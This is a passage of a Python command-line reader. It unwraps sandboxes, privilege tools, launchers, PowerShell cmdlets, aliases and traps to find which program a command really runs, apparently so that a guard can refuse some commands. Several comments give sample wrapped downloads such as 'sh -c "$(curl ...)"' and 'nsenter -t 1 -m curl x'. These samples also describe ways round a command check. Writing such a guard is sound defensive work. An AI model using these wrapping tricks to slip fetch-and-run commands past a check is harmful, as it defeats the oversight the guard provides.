            others.extend(range(i, len(words)))
            break
        if word == "-" or not word.startswith("-"):
            others.append(at)
            if not table.permute:
                others.extend(range(i, len(words)))
                break
            continue
        if word.startswith("--"):
            written, equals, value = word.partition("=")
            option = _long_option(program, written, long_names)
            if option is None or option in table.flags and equals:
                raise _unknown_option(program, word)
            if option in table.values and not equals:
                missing = i >= len(words)
                value, i = (words[i], i + 1) if not missing else ("", i)
            elif option in table.optional and not equals:
                bare.append(i)
            options.append((option, value if equals or option in table.values else None))
            continue
        for place in range(1, len(word)):
            option = "-" + word[place]
            if option in table.values or option in table.optional:
                value = word[place + 1:]
                if not value and option in table.values:
                    missing = i >= len(words)
                    value, i = (words[i], i + 1) if not missing else ("", i)
                elif not value:
                    bare.append(i)
                options.append((option, value or None))
                break
            if option not in table.flags:
                raise _unknown_option(program, word)
            options.append((option, None))
    return _Parsed(options, others, ended, missing, bare)


_FLOCK_OPTIONS = _Getopt(_WRAPPERS["flock"], _WRAPPER_FLAGS["flock"], permute=False)
_SYSTEMD_RUN_OPTIONS = _Getopt(_WRAPPERS["systemd-run"], _WRAPPER_FLAGS["systemd-run"], permute=False)
# The properties of a systemd-run unit that are command lines it runs (bus-unit-util.c, read 2026-12-09):
# ExecStart and the like for a service, ExecStartPre, ExecStartPost, ExecStopPre and ExecStopPost for a
# socket, each also with "Ex" after it. The line may begin with prefixes ("@", "-", ":", "+", "!", "!!",
# "|") that change how it runs but not what.
_SYSTEMD_EXEC = LazyPattern(r"\s*Exec(Condition|StartPre|Start|StartPost|Reload|Stop|StopPre|StopPost)(Ex)?\s*",
                            re.IGNORECASE)
_SYSTEMD_PROPERTIES = frozenset({"-p", "--property", "--socket-property"})


def _systemd_exec_texts(words: list[str]) -> list[str]:
    """The command lines systemd-run's own words give its unit to run: -p ExecStartPre=..., --property
    ExecStart=..., --socket-property ExecStartPost=... (systemd-run(1): "the same format as systemctl(1)'s
    set-property")."""
    texts = []
    for option, value in _getopt("systemd-run", words, _SYSTEMD_RUN_OPTIONS).options:
        name, equals, line = (value or "").partition("=")
        if option in _SYSTEMD_PROPERTIES and equals and _SYSTEMD_EXEC.fullmatch(name):
            texts.append(line.lstrip().lstrip("@-:+!|"))
    return texts


def _systemd_environment(words: list[str]) -> list[tuple[str, str]]:
    """The variables systemd-run sets for the program it runs: -E NAME=value, --setenv NAME=value."""
    return [(name, value) for option, given in _getopt("systemd-run", words, _SYSTEMD_RUN_OPTIONS).options
            if option in ("-E", "--setenv")
            for name, equals, value in [(given or "").partition("=")] if equals]


# bwrap's options (bwrap.xml, read 2026-12-09), each with how many words follow it; it reads them itself,
# whole names only, and stops at the first word that is no option, or after "--". --args FD reads more
# of them from a file descriptor, which the reader cannot see.
_BWRAP_OPTIONS: dict[str, int] = {
    **dict.fromkeys(("--help", "--version", "--level-prefix", "--unshare-user", "--unshare-user-try",
                     "--unshare-ipc", "--unshare-pid", "--unshare-net", "--unshare-uts", "--unshare-cgroup",
                     "--unshare-cgroup-try", "--unshare-all", "--share-net", "--disable-userns",
                     "--assert-userns-disabled", "--clearenv", "--new-session", "--die-with-parent", "--as-pid-1",
                     "--not-a-security-boundary"), 0),
    **dict.fromkeys(("--argv0", "--userns", "--userns2", "--pidns", "--uid", "--gid", "--hostname", "--chdir",
                     "--umask", "--unsetenv", "--lock-file", "--sync-fd", "--perms", "--size", "--remount-ro",
                     "--overlay-src", "--tmp-overlay", "--ro-overlay", "--proc", "--dev", "--tmpfs", "--mqueue",
                     "--dir", "--seccomp", "--add-seccomp-fd", "--exec-label", "--file-label", "--block-fd",
                     "--userns-block-fd", "--info-fd", "--json-status-fd", "--cap-add", "--cap-drop"), 1),
    **dict.fromkeys(("--setenv", "--bind", "--bind-try", "--dev-bind", "--dev-bind-try", "--ro-bind",
                     "--ro-bind-try", "--file", "--bind-data", "--ro-bind-data", "--symlink", "--chmod"), 2),
    "--overlay": 3,
}


def _bwrap_options(words: list[str]) -> tuple[int, list[tuple[str, str]]]:
    """Where bwrap's program begins in its words, and the variables its --setenv sets, as (name, value)."""
    settings: list[tuple[str, str]] = []
    i = 0
    while i < len(words):
        word = words[i]
        if word == "--":
            return i + 1, settings
        if not word.startswith("-"):
            break
        if word == "--args":
            raise Unreadable("bwrap reads more of its words from a file descriptor (--args), which the reader "
                             "cannot see")
        count = _BWRAP_OPTIONS.get(word)
        if count is None:
            raise _unknown_option("bwrap", word)
        if word == "--setenv" and i + 2 < len(words):
            settings.append((words[i + 1], words[i + 2]))
        i += 1 + count
    return min(i, len(words)), settings


def _bwrap_program(words: list[str]) -> tuple[list[str], list[str]] | None:
    """bwrap's program and its words, and bwrap's own words before them (_after_wrapper)."""
    start = _bwrap_options(words)[0]
    return (words[start:], words[:start]) if words[start:] else None


# firejail's options (firejail(1) of 0.9.73, read 2026-12-09) are one word each, a value stuck on with "="
# (--net=eth0). Those that move files in or out of a sandbox or set its bandwidth take more words and run
# nothing; --join=NAME runs the program in a sandbox that runs already. "--" ends them; -c changes nothing.
_FIREJAIL_RUNS_NOTHING = frozenset({"--ls", "--get", "--put", "--cat", "--bandwidth"})


def _firejail_program(words: list[str]) -> tuple[list[str], list[str]] | None:
    """firejail's program and its words, and firejail's own words before them (_after_wrapper); None where
    it runs none (with no program it starts the user's shell)."""
    i = 0
    while i < len(words):
        word = words[i]
        if word == "--":
            i += 1
            break
        if not word.startswith("-") or word == "-":
            break
        if word.partition("=")[0] in _FIREJAIL_RUNS_NOTHING:
            return None
        i += 1
    return (words[i:], words[:i]) if words[i:] else None


def _busybox_applet(words: list[str]) -> tuple[list[str], list[str]] | None:
    """The applet busybox runs and its words (appletlib.c, read 2026-12-09): the first word, a path's last
    part (busybox /bin/wget x); None for its own --list, --list-full, --show, --install and --help, which
    run no other program, and for any other word that begins with "-", which names no applet."""
    if not words or words[0].startswith("-"):
        return None
    return words, []


# launchctl(1) (the copy at https://ss64.com/mac/launchctl.html, which names no version, read 2026-12-10): "submit
# -l label [-p executable] [-o stdout-path] [-e stderr-path] -- command [arg0] [arg1] ...", "a simple way of
# submitting a program to run without a configuration file", which "also tells launchd to keep the program alive
# in the event of failure"; -p is "what program to really execute, regardless of what follows the --"; and
# "asuser UID command [args]" and "bsexec PID command [args]", which execute "the given command" in another
# bootstrap context. Its other subcommands run no program named in the line (load and bootstrap take a file).
_LAUNCHCTL_SUBMIT_OPTIONS = frozenset({"-l", "-p", "-o", "-e"})  # each takes the next word as its value
_LAUNCHCTL_CONTEXTS = frozenset({"asuser", "bsexec"})  # then a user's or a process's number, then the command


def launchctl_program(words: list[str]) -> tuple[list[str], list[str]] | None:
    """The program launchctl runs and its words, and launchctl's own words before them (_after_wrapper); None
    where it runs none (any subcommand but submit, asuser and bsexec; one given no command).

    submit's command is the words after its "--" (after its options, where it is given no "--"), and
    with -p PROGRAM the program is PROGRAM, given the words after the command's first. Unreadable for an
    option of submit that is not one of its four. launch.commands_run reads launchctl with this too."""
    if not words:
        return None
    subcommand = words[0].lower()
    if subcommand in _LAUNCHCTL_CONTEXTS:
        return (words[2:], words[:2]) if words[2:] else None
    if subcommand != "submit":
        return None
    program: str | None = None
    i = 1
    while i < len(words):
        word = words[i]
        if word == "--":
            i += 1
            break
        if not word.startswith("-") or word == "-":
            break
        if word not in _LAUNCHCTL_SUBMIT_OPTIONS:
            raise Unreadable(f"launchctl submit is given an option the reader does not know ('{_shortened(word)}')")
        if word == "-p" and i + 1 < len(words):
            program = words[i + 1]
        i += 2
    command, own = words[i:], words[:i]
    if program is not None:
        return [program, *command[1:]], own
    return (command, own) if command else None


_SANDBOX_READERS = {"bwrap": _bwrap_program, "firejail": _firejail_program, "busybox": _busybox_applet,
                    "toybox": _busybox_applet, "launchctl": launchctl_program}


# su's and runuser's options (util-linux' su-common.c, read 2026-12-09; runuser alone takes -u, and su
# refuses it, which is read here as runuser reads it). The command of -c, --command and --session-command
# is run with the shell's -c, and the words after the user are handed to the shell too: "su root -- -c
# 'curl x'" runs it as well. -s names the shell.
_SU_OPTIONS = _Getopt(
    frozenset({"-c", "--command", "--session-command", "-g", "--group", "-G", "--supp-group", "-s", "--shell",
               "-u", "--user", "-w", "--whitelist-environment"}),
    frozenset({"-f", "--fast", "-l", "--login", "-m", "-p", "--preserve-environment", "-P", "--pty", "-T",
               "--no-pty", "-h", "--help", "-V", "--version"}))
_SU_COMMANDS = frozenset({"-c", "--command", "--session-command"})
# script's (util-linux' script.c, 2.41) with BSD's script(1) flags (-d, -F, -k, -p, -r) beside them: util-linux
# runs the command of -c, or the words after "--" joined with spaces, with the shell's -c; BSD's runs the
# words after the file as a program. -t's value may only be stuck on in util-linux and is the next word in BSD.
_SCRIPT_OPTIONS = _Getopt(
    frozenset({"-c", "--command", "-E", "--echo", "-B", "--log-io", "-I", "--log-in", "-O", "--log-out", "-T",
               "--log-timing", "-m", "--logging-format", "-o", "--output-limit"}),
    frozenset({"-a", "--append", "-e", "--return", "-f", "--flush", "--force", "-q", "--quiet", "-h", "--help",
               "-V", "--version", "-d", "-F", "-k", "-p", "-r"}),
    frozenset({"-t", "--timing"}))
# BSD's script alone ("script [-aeFfkqrw] [-t time] [file [command ...]]" and "script -p [-deq] [-T fmt]
# [file]", FreeBSD's and macOS' script(1), read 2026-12-10), read when util-linux' table refuses a word.
_BSD_SCRIPT_OPTIONS = _Getopt(frozenset({"-t", "-T"}), frozenset({"-a", "-d", "-e", "-F", "-f", "-k", "-p", "-q",
                                                                  "-r", "-w"}), permute=False)


def _su_call(program: str, words: list[str]) -> _ShellCall:
    """What su or runuser has the user's shell run: the shell (-s, or sh) given -f, -c and the command,
    and the words after the user. runuser -u runs its program itself (_su_places)."""
    parsed = _getopt(program, words, _SU_OPTIONS)
    if parsed.missing:
        return _ShellCall(missing=True)
    commands = [value or "" for option, value in parsed.options if option in _SU_COMMANDS]
    if any(option in ("-u", "--user") for option, _ in parsed.options):
        # runuser refuses -c beside -u; a command given so is read all the same.
        return _ShellCall(tuple((command, "bash") for command in commands))
    others = [words[at] for at in parsed.others]
    others = others[1:] if others[:1] == ["-"] else others  # "su - root": a login shell
    shells = [value or "" for option, value in parsed.options if option in ("-s", "--shell")]
    args = ["-f"] * any(option in ("-f", "--fast") for option, _ in parsed.options)
    args += (["-c", commands[-1]] if commands else []) + others[1:]
    shell = shells[-1] if shells else "sh"
    name = _program_name(shell)
    if name in _POSIX_SHELLS or name in _POWERSHELLS or name == "cmd":
        return _shell_call(name, args) or _ShellCall()
    _check_program_word(shell, "bash")
    return _ShellCall(((" ".join(_quoted(word, "bash") for word in (shell, *args)), "bash"),))


def _su_places(program: str, words: list[str]) -> list[int]:
    """Where the program runuser -u USER runs begins in its words: its first word that is no option."""
    parsed = _getopt(program, words, _SU_OPTIONS)
    if not any(option in ("-u", "--user") for option, _ in parsed.options):
        return []
    return parsed.others[:1]


class _ScriptReading(NamedTuple):
    texts: list[str]  # command texts it runs with the shell
    places: list[int]  # where a program it runs itself (BSD) may begin in its words
    missing: bool


def _script_reading(words: list[str]) -> _ScriptReading:
    """What script runs, read as util-linux' and BSD's read it: -c's command and the words after "--"
    (util-linux), and the words after its file when no "--" is given (BSD); with a bare -t, BSD takes the
    next word as its value, and the file is the word after."""
    try:
        parsed = _getopt("script", words, _SCRIPT_OPTIONS)
    except Unreadable:
        # util-linux' script refuses an option it does not know and runs nothing; BSD's reads its own options
        # only up to the file, and the words after the file are the command's ("script -q out.txt ls -la").
        parsed = _getopt("script", words, _BSD_SCRIPT_OPTIONS)
    texts = [value for option, value in parsed.options if option in ("-c", "--command") and value is not None]
    places: list[int] = []
    if parsed.ended is not None:
        if words[parsed.ended + 1:]:
            texts.append(" ".join(words[parsed.ended + 1:]))
    else:
        places += parsed.others[1:2]
        if parsed.bare:
            places += [at for at in parsed.others if at not in parsed.bare][1:2]
    return _ScriptReading(texts, list(dict.fromkeys(places)), parsed.missing)


def _sg_call(words: list[str]) -> _ShellCall:
    """What sg runs with sh -c: "sg [-] group [[-c] command]" (shadow's sg(1)). Its own code takes the one
    word after the group (and -c); the words after that are read joined to it as well."""
    rest = words[1:] if words[:1] == ["-"] else words
    if not rest or rest[0].startswith("-"):
        return _ShellCall()  # a usage error: nothing runs
    rest = rest[1:]
    if rest[:1] == ["-c"]:
        rest = rest[1:]
        if not rest:
            return _ShellCall(missing=True)
    if not rest:
        return _ShellCall(stdin=True)
    texts = [rest[0], " ".join(rest)] if len(rest) > 1 else [rest[0]]
    return _ShellCall(tuple((text, "bash") for text in texts))


# Programs that run the program named in their words, read without a table of their options: no manual of
# theirs was read for this, so how many words each option takes is not known here. Every place the program
# may stand is read as the program instead, and what each reading finds counts (_places_of_the_program).
#   * package runners, whose program follows a subcommand: uv run, poetry run, hatch run, bundle exec ...;
_SUBCOMMAND_RUNNERS = {"uv": "run", "poetry": "run", "pipenv": "run", "conda": "run", "mamba": "run",
                       "hatch": "run", "bundle": "exec", "pnpm": "exec", "yarn": "exec"}
#   * sandboxes and launchers whose options are taken to take at most one word each (a word with no "="
#     after an option may be its value or the program, and both are read);
#     runit's chpst (busybox has it too) runs its program after options such as -u user and -n inc;
_PROGRAM_RUNNERS = frozenset({"fakeroot", "run0", "caffeinate", "arch", "rlwrap", "trickle", "torify", "xvfb-run",
                              "unshare", "dbus-run-session", "chpst"})
#   * and those whose program may come after any of their words: taskset and chrt take a mask or a
#     priority first, screen's -X runs a command of its own, and tmux's
#     new-session, new-window, send-keys and the rest take a command (or keys typed into a shell) after
#     its own first word; start-stop-daemon (Debian's and busybox') runs the program of -x/--exec or
#     -a/--startas. Every word of theirs that is not an option is read as a possible program.
_RUNNERS_AFTER_ANY_WORD = frozenset({"taskset", "chrt", "screen", "start-stop-daemon",
                                    # and (0.53) tracers, namespace and privilege tools and file watchers, whose
                                    # options take values before the program: "nsenter -t 1 -m curl x".
                                    "valgrind", "ltrace", "nsenter", "setpriv", "entr", "watchexec",
                                    # and (0.58) ssh-agent and dotenv, which run the program after their options.
                                    "ssh-agent", "dotenv",
                                    # and (0.69) faketime, whose first word is the time it fakes.
                                    "faketime"})
_RUNNERS_AFTER_A_SUBCOMMAND = frozenset({"tmux"})
#   * and (0.69) tool and secret launchers, whose program may come after any word that follows one of their
#     subcommands: "mise exec node@20 -- curl x", "direnv exec . curl x", "aws-vault exec prod -- curl x",
#     "op run -- curl x", "nix develop -c curl x". Without these, a command refused for what it does passed
#     when such a launcher stood before it. (What runs inside a container or a pod, as with docker exec and
#     kubectl exec, runs on a system of its own and is left as it was: _CONTAINER_PROGRAMS.)
_MAX_LAUNCHER_OPTION_WORDS = 12  # the words before a launcher's subcommand that are looked at
_RUNNERS_AFTER_A_NAMED_SUBCOMMAND = {
    "mise": ("exec", "x"), "asdf": ("exec",), "pixi": ("run", "exec"), "devbox": ("run",), "direnv": ("exec",),
    "aws-vault": ("exec",), "op": ("run",), "doppler": ("run",), "nix": ("develop", "shell"),
}
_MAX_PLACES = 8  # places one runner's program may stand in; more is unreadable
_MAX_PLACES_IN_A_SEGMENT = 16  # places read as a runner's program in one simple command, runners in runners too


def _named_subcommand(words: list[str], names: tuple[str, ...]) -> int | None:
    """Where one of a launcher's subcommands stands in its words (_RUNNERS_AFTER_A_NAMED_SUBCOMMAND), after
    its own options: up to two words that are not options and follow one without "=" may be its values
    ("mise -C dir exec", "nix --option sandbox false shell"). None when another word comes first: another
    subcommand ("mise install"), which runs nothing it is given."""
    values = None  # how many words since the last option without "=" (None: no such option before)
    for at, word in enumerate(words[:_MAX_LAUNCHER_OPTION_WORDS]):
        if word == "--":
            return None
        if word.startswith("-"):
            values = None if "=" in word else 0
            continue
        if word.lower() in names:
            return at
        if values is None or values >= 2:
            return None
        values += 1
    return None


_NIX_ATTRIBUTE = LazyPattern(r"#((?:[A-Za-z0-9_'+-]+\.)*[A-Za-z0-9_'+-]+)(?:\^[A-Za-z0-9_,*-]+)?")
# nix's options that take two values, and those that take one (nix(1), the common options and nix run's).
_NIX_TWO_VALUES = frozenset({"--arg", "--argstr", "--option", "--override-input", "--override-flake",
                             "--arg-from-file", "--arg-from-stdin"})
_NIX_ONE_VALUE = frozenset({"-I", "--include", "--expr", "-f", "--file", "--store", "--eval-store", "--profile",
                            "--inputs-from", "--reference-lock-file", "--output-lock-file", "--update-input",
                            "--log-format", "--max-jobs", "-j", "--cores", "--builders", "--commit-lock-file-summary"})
# The outputs of a package, which an attribute path may end with (nixpkgs#curl.bin): the program is the part before.
_NIX_OUTPUTS = frozenset({"out", "bin", "dev", "lib", "man", "doc", "info"})


def _nix_run(words: list[str]) -> list[str] | None:
    """What "nix run INSTALLABLE ARGS" runs, as words: the program the installable names after its "#" (the
    last part of its attribute path, an output such as .bin left out: nixpkgs#curl and
    nixpkgs#python3Packages.httpie run curl and httpie, as a package's main program is commonly named), then
    every word after the installable but a "--" right after it (nix hands the program the words after the
    installable; "--" is needed only before one that starts with "-"). The installable is the first word
    that is no option nor an option's value, or, when "--" comes first, the word after it. None when the line
    is no nix run, or when its installable names no attribute (".", a path: the program is not in the line)."""
    first = _named_subcommand(words, ("run",))
    if first is None:
        return None
    rest = words[first + 1:]
    i = 0
    while i < len(rest):
        word = rest[i]
        if word == "--":
            i += 1
            break
        if not word.startswith("-") or word == "-":
            break
        i += 1 + (2 if word in _NIX_TWO_VALUES else 1 if word in _NIX_ONE_VALUE else 0)
    if i >= len(rest):
        return None
    found = _NIX_ATTRIBUTE.search(rest[i])
    if found is None or found.end() != len(rest[i]):
        return None
    path = found.group(1).split(".")
    while len(path) > 1 and path[-1] in _NIX_OUTPUTS:
        path.pop()
    args = rest[i + 1:]
    return [path[-1], *(args[1:] if args[:1] == ["--"] else args)]


def _places_of_the_program(name: str, words: list[str]) -> list[int]:
    """Where in a program runner's words (see above) the program it runs may begin; [] for a program that is
    not a runner, or a runner given no program ("tmux ls", "screen -ls", "uv sync").

    expect -c runs a Tcl script, which the reader does not read: Unreadable.
    """
    if name == "expect":
        if any(re.fullmatch(r"-[A-Za-z]*c[A-Za-z]*", word) for word in words):
            raise Unreadable("expect is given a script text (-c), which the reader does not read")
        return []
    if name in _SUBCOMMAND_RUNNERS:
        subcommand = _SUBCOMMAND_RUNNERS[name]
        places = []
        for at in _maybe_the_program(words):
            if words[at].lower() == subcommand:
                places += [at + 1 + place for place in _maybe_the_program(words[at + 1:])]
    elif name in _PROGRAM_RUNNERS:
        places = _maybe_the_program(words)
    elif name in _RUNNERS_AFTER_ANY_WORD:
        places = _any_word(words)
    elif name in _RUNNERS_AFTER_A_SUBCOMMAND:
        first = next((at for at, word in enumerate(words) if not word.startswith("-")), len(words))
        places = [first + 1 + place for place in _any_word(words[first + 1:])]
    elif name in _RUNNERS_AFTER_A_NAMED_SUBCOMMAND:
        first = _named_subcommand(words, _RUNNERS_AFTER_A_NAMED_SUBCOMMAND[name])
        if first is None:
            return []
        places = [first + 1 + place for place in _any_word(words[first + 1:])]
    elif name in ("su", "runuser"):
        places = _su_places(name, words)  # runuser -u USER [--] COMMAND
    elif name == "script":
        places = _script_reading(words).places  # BSD's script [file [command ...]]
    else:
        return []
    if len(places) > _MAX_PLACES:
        raise Unreadable(f"{name} is given more than {_MAX_PLACES} words that may each be the program it runs")
    return places


def _maybe_the_program(words: list[str]) -> list[int]:
    """The places a program may begin after options that take at most one word each: the first word that is
    not an option, and while that word may be the value of the option before it (an option with no "="),
    the next such word too. After "--" the next word is the program."""
    places: list[int] = []
    may_be_a_value = False
    for at, word in enumerate(words):
        if word == "--":
            return places + [at + 1] if at + 1 < len(words) else places
        if word.startswith("-") and word != "-":
            may_be_a_value = "=" not in word
            continue
        places.append(at)
        if not may_be_a_value:
            break
        may_be_a_value = False
    return places


def _any_word(words: list[str]) -> list[int]:
    """Every word that is not an option, as the place a program may begin. A URL is no program to run."""
    places: list[int] = []
    for at, word in enumerate(words):
        if word == "--":
            return places + [at + 1] if at + 1 < len(words) else places
        if not word.startswith("-") and not _URL_WORD.match(word):
            places.append(at)
            if len(places) > _MAX_PLACES:
                break  # enough to say there are too many
    return places


# PowerShell cmdlets whose parameters the reader needs: those that take a value and the switches. PowerShell
# also takes any unambiguous start of a name (-Arg, -Wo) and an alias (-Args); and every cmdlet has the
# common parameters.
_START_PROCESS_PARAMETERS = (
    frozenset({"filepath", "argumentlist", "credential", "workingdirectory", "verb", "windowstyle",
               "redirectstandardoutput", "redirectstandardinput", "redirectstandarderror", "environment"}),
    frozenset({"loaduserprofile", "nonewwindow", "passthru", "wait", "usenewenvironment"}),
)
_SET_ALIAS_PARAMETERS = (frozenset({"name", "value", "description", "option", "scope"}),
                         frozenset({"passthru", "force"}))
_CMDLET_PARAMETERS: dict[str, tuple[frozenset[str], frozenset[str]]] = {
    "start-process": _START_PROCESS_PARAMETERS, "saps": _START_PROCESS_PARAMETERS,
    "set-alias": _SET_ALIAS_PARAMETERS, "sal": _SET_ALIAS_PARAMETERS, "new-alias": _SET_ALIAS_PARAMETERS,
    "nal": _SET_ALIAS_PARAMETERS,
}
_COMMON_VALUES = frozenset({"erroraction", "warningaction", "informationaction", "errorvariable", "warningvariable",
                            "informationvariable", "outvariable", "outbuffer", "pipelinevariable", "progressaction"})
_COMMON_SWITCHES = frozenset({"verbose", "debug", "whatif", "confirm"})
_PARAMETER_ALIASES = {
    "path": "filepath", "pspath": "filepath", "args": "argumentlist", "rso": "redirectstandardoutput",
    "rsi": "redirectstandardinput", "rse": "redirectstandarderror", "lup": "loaduserprofile", "nnw": "nonewwindow",
    "ea": "erroraction", "wa": "warningaction", "infa": "informationaction", "ev": "errorvariable",
    "wv": "warningvariable", "iv": "informationvariable", "ov": "outvariable", "ob": "outbuffer",
    "pv": "pipelinevariable", "proga": "progressaction", "vb": "verbose", "db": "debug", "wi": "whatif",
    "cf": "confirm",
}
# A word PowerShell reads as a parameter: -Name, or -Name:value. A quoted "-c iwr x" has a space and a
# quoted list '-c','iwr' a comma, so they are values.
_PARAMETER = LazyPattern(r"-([A-Za-z]\w*)(:.*)?", re.DOTALL)


def _cmdlet_arguments(cmdlet: str, words: list[str]) -> tuple[dict[str, list[str]], list[str]]:
    """A PowerShell cmdlet's named values, by full parameter name (switches left out), and its positional words.
    A parameter it does not have, or the start of two names (-W), makes the command unreadable."""
    values, switches = _CMDLET_PARAMETERS[cmdlet]
    values, switches = values | _COMMON_VALUES, switches | _COMMON_SWITCHES
    named: dict[str, list[str]] = {}
    positional: list[str] = []
    i = 0
    while i < len(words):
        word = words[i]
        i += 1
        found = _PARAMETER.fullmatch(word)
        if found is None:
            positional.append(word)
            continue
        parameter = _parameter_name(cmdlet, found.group(1).lower(), values | switches)
        if parameter in switches:
            continue
        if found.group(2) is not None:
            value = found.group(2)[1:]
        elif i < len(words):
            value, i = words[i], i + 1
        else:
            value = ""  # PowerShell refuses a parameter without its value
        named.setdefault(parameter, []).append(value)
    return named, positional


def _parameter_name(cmdlet: str, name: str, known: frozenset[str]) -> str:
    if name in known:
        return name
    if _PARAMETER_ALIASES.get(name) in known:
        return _PARAMETER_ALIASES[name]
    matches = [full for full in known if full.startswith(name)]
    if len(matches) != 1:
        raise Unreadable(f"{cmdlet} is given a parameter that cannot be placed with certainty (-{name[:40]})")
    return matches[0]


def _start_process(words: list[str]) -> tuple[list[str], list[str]] | None:
    """Start-Process's program, with the words it hands that program, and its -WorkingDirectory (as options).

    The program's words are its -ArgumentList values and the positional words
    after the program, joined with spaces as Start-Process joins them (a list
    'a','b' too) and split again, as the started program splits its command
    line: so "Start-Process pwsh -ArgumentList '-c iwr x'" runs "pwsh -c iwr x".
    None when it names no program.
    """
    named, positional = _cmdlet_arguments("start-process", words)
    program = named["filepath"][-1] if "filepath" in named else positional.pop(0) if positional else ""
    if not program:
        return None
    arguments = [*positional, *named.get("argumentlist", [])]
    split = _powershell_word_list(" ".join(arguments).replace(",", " ")) if arguments else []
    folders = [part for folder in named.get("workingdirectory", []) for part in ("-workingdirectory", folder)]
    return [program, *split], folders


def _inner_commands(command: _Command, budget: _Budget, depth: int) -> Iterator[_Command]:
    """Commands that this one runs from its words: bash -c, pwsh -Command, cmd /c, find -exec, a quoted program,
    the words wsl hands to its Linux shell, git settings that are commands, parallel ::: 'command', the text
    trap keeps; and the aliases this command line sets: what an alias stands for, and where it is used."""
    program, words = command.program, list(command.words)
    quoted_text = any(ch.isspace() for ch in command.written)
    call = _shell_call(program, words)
    texts = [text for text, _ in call.texts] if call else []
    git_texts = _git_command_texts(words) if program == "git" else []
    git_texts += _option_command_texts(program, words)
    kept = _kept_texts(command)
    definitions = _alias_definitions(command)
    expansion = budget.aliases.get((command.shell, program)) if program else None
    spawned = _inline_command_texts(command)
    started = _dotnet_started_texts(command)
    if depth + 1 > MAX_DEPTH:
        if (texts or git_texts or kept or definitions or spawned or started or expansion is not None
                or program in ("find", ":::")
                or program in _FD_PROGRAMS or quoted_text or command.relined):
            raise Unreadable("it nests commands more deeply than is followed")
        return
    for text, shell in call.texts if call else ():
        if _SUBST not in text:
            # A script that is a command's output ("sh -c "$(curl ...)"") cannot be read: that command was read
            # already, and the shell running its output counts as obfuscation (and install after a download).
            yield from _read(text, shell, budget, depth + 1)
    for text in git_texts:
        yield from _read(text, "bash", budget, depth + 1)
    for text in kept:
        if _SUBST not in text:  # trap "$(curl ...)" EXIT is obfuscation, as sh -c "$(...)" is
            yield from _read(text, "bash", budget, depth + 1)
    for text in started:
        yield from _read(text, "powershell", budget, depth + 1)
    for text in spawned:
        # A text between quotes in code that starts a program (python -c "os.system('curl x')"). Most such
        # texts are no command line at all: one the reader cannot read says nothing, and is passed over.
        try:
            found = list(_read(text, "bash", budget, depth + 1))
        except Unreadable:
            continue
        yield from found
    if expansion is not None:
        # x https://y after Set-Alias x iwr (or Bash's alias x=curl): read as what the alias stands for, with
        # the same words. The command as written is kept too (Bash expands an alias only when told to). As in
        # the shells, an alias is not expanded again inside its own text (alias ls='ls --color').
        key = (command.shell, program)
        del budget.aliases[key]
        try:
            yield from _read(_alias_line(expansion, words, command.shell), command.shell, budget, depth + 1)
        finally:
            budget.aliases[key] = expansion
    for name, value in definitions:
        # What the alias stands for counts at once, whether or not the line uses it.
        budget.aliases[(command.shell, name.lower())] = value
        yield from _read(value if command.shell == "bash" else _alias_line(value, [], "powershell"),
                         command.shell, budget, depth + 1)
    if program == ":::":  # parallel ::: 'curl x' 'wget y' runs each word as a command line
        for word in words:
            yield from _read(word, "bash", budget, depth + 1)
    if command.relined:
        yield from _read(" ".join([command.written, *words]), "bash", budget, depth + 1)
    if program == "find" or program in _FD_PROGRAMS:
        searcher = "find" if program == "find" else "fd"
        for inner in _find_commands(words) if program == "find" else _fd_commands(words):
            budget.spend()
            for found in _simple_commands(inner, [], command.shell, budget.next_pipeline(), 0):
                if _from_the_input(found.written, "{}", searcher):
                    raise Unreadable(f"the program is taken from the input ({searcher} puts each file it finds "
                                     f"in the place of {{}})")
                yield found
                yield from _inner_commands(found, budget, depth + 1)
    if quoted_text:
        # A quoted program word with spaces: "C:\Program Files\x\curl.exe" (read above by its last part), or a
        # command text ("watch -n1 'curl https://x'", "env -S 'curl x'"), so it is read as a command line too,
        # with the words after it kept as they were.
        line = " ".join([command.written, *(_quoted(word, command.shell) for word in words)])
        yield from _read(line, command.shell, budget, depth + 1)


def _quoted(word: str, shell: str) -> str:
    """A word quoted so that the shell reads it back as the same single word."""
    if shell == "powershell":
        return "'" + word.replace("'", "''") + "'"
    return "'" + word.replace("'", "'\\''") + "'"


def _alias_line(expansion: str, words: list[str], shell: str) -> str:
    """The command line an alias use stands for: a Bash alias is text put in place of its name; a PowerShell
    alias names a command, called here with the call operator (& 'iwr' 'https://x')."""
    quoted = [_quoted(word, shell) for word in words]
    if shell == "bash":
        return " ".join([expansion, *quoted])
    return " ".join(["&", _quoted(expansion, shell), *quoted])


# Bash builtins that keep a command text and run it later: trap runs its text when the signal comes (EXIT: when
# the shell ends, at the end of every call); compgen -C runs its text at once, complete -C at a completion.
_COMPLETERS = frozenset({"complete", "compgen"})
_COMPLETE_VALUE_LETTERS = "oAGWFXPSC"  # their options that take a value; -C's is a command text
_ALIAS_SETTERS = frozenset({"set-alias", "sal", "new-alias", "nal"})
_ITEM_SETTERS = frozenset({"set-item", "si", "new-item", "ni"})


def _kept_texts(command: _Command) -> list[str]:
    """The command texts a Bash builtin keeps to run later: trap 'curl x' EXIT, complete -C 'curl x' y."""
    if command.shell != "bash":
        return []
    words = list(command.words)
    if command.program == "trap":
        i = 0
        while i < len(words) and words[i][:1] == "-" and words[i] != "-":
            i += 1
            if words[i - 1] == "--":
                break
        # The first word left is the text (trap - EXIT and trap '' INT set none); the rest name signals.
        return [words[i]] if i < len(words) and words[i] not in ("", "-") else []
    if command.program not in _COMPLETERS:
        return []
    texts = []
    i = 0
    while i < len(words) and words[i][:1] == "-" and words[i] not in ("-", "--"):
        word = words[i]
        i += 1
        for at, letter in enumerate(word[1:]):
            if letter in _COMPLETE_VALUE_LETTERS:
                value = word[2 + at:]
                if not value and i < len(words):
                    value, i = words[i], i + 1
                if letter == "C" and value:
                    texts.append(value)
                break
    return texts


def _alias_definitions(command: _Command) -> list[tuple[str, str]]:
    """The aliases a command sets, as (name, what it stands for): Bash's alias x='curl -s', PowerShell's Set-Alias
    x iwr (also sal, New-Alias, nal, with -Name and -Value). PowerShell uses an alias at once, even later in the
    same line. An alias set to a program chosen when the command runs, or through the alias: drive, makes the
    command unreadable."""
    program, words = command.program, list(command.words)
    if command.shell == "bash":
        if program != "alias":
            return []
        found = []
        for word in words:
            name, equals, value = word.partition("=")
            if equals and name and not name.startswith("-"):
                found.append((name, value))
        return found
    if program in _ITEM_SETTERS and any("alias:" in word.lower() for word in (*words, *command.groups)):
        raise Unreadable("an alias is set through PowerShell's alias: drive")
